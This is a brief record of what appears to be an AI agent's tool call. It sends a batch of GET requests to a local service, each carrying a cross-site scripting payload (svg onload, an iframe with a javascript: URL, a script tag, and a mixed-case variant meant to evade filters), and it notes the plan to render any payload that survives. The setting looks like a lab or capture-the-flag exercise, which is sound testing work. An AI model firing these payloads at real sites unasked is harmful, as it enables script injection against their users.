# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 预期全部因 \u003c 被拦截返回 Sorry 提示; 若有存活则改用 use_browser 渲染","directly_call_identifier":"tag_variant_payload_batch","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32881","concurrent":1,"https":"no","max-body-size":4096,"method":"GET","paths":"/page?name=%3Csvg%20onload=alert(%27XSS%27)%3E\n/page?name=%3Ciframe%20src=javascript:alert(%27XSS%27)%3E\n/page?name=%3Cscript%3Ealert(%27XSS%27)\n/page?name=%3CsVg%20OnLoAd=alert(%27XSS%27)%3E","timeout":10}}
```

